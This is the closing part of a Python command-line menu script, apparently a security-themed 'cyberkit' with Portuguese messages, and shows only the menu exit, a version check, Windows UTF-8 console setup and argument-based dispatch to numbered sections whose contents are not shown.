            print(C.DIM    + "  Alfredo Ociola Francisco Romano · Angola 2025" + C.RESET)
            print()
            sys.exit(0)
        elif choice in fn_map:
            fn_map[choice]()
        else:
            warn("Opção inválida. Tente novamente.")
            time.sleep(1)

# ─────────────────────────────────────────────
#  ENTRY POINT
# ─────────────────────────────────────────────
if __name__ == "__main__":
    if sys.version_info < (3, 7):
        print("Python 3.7+ necessário.")
        sys.exit(1)

    # Configurar encoding UTF-8 no Windows
    if IS_WINDOWS:
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
            # Activar UTF-8 no CMD: chcp 65001
            os.system("chcp 65001 >nul 2>&1")
        except Exception:
            pass

    if len(sys.argv) > 1:
        area_arg = sys.argv[1]
        fn_map = {
            "1": area_01, "2": area_02, "3": area_03, "4": area_04,
            "5": area_05, "6": area_06, "7": area_07, "8": quick_reference,
        }
        if area_arg in fn_map:
            banner()
            fn_map[area_arg]()
        else:
            python_exe = "python" if IS_WINDOWS else "python3"
            print(f"Uso: {python_exe} aofr_tech_cyberkit.py [1-8]")
    else:
        menu()
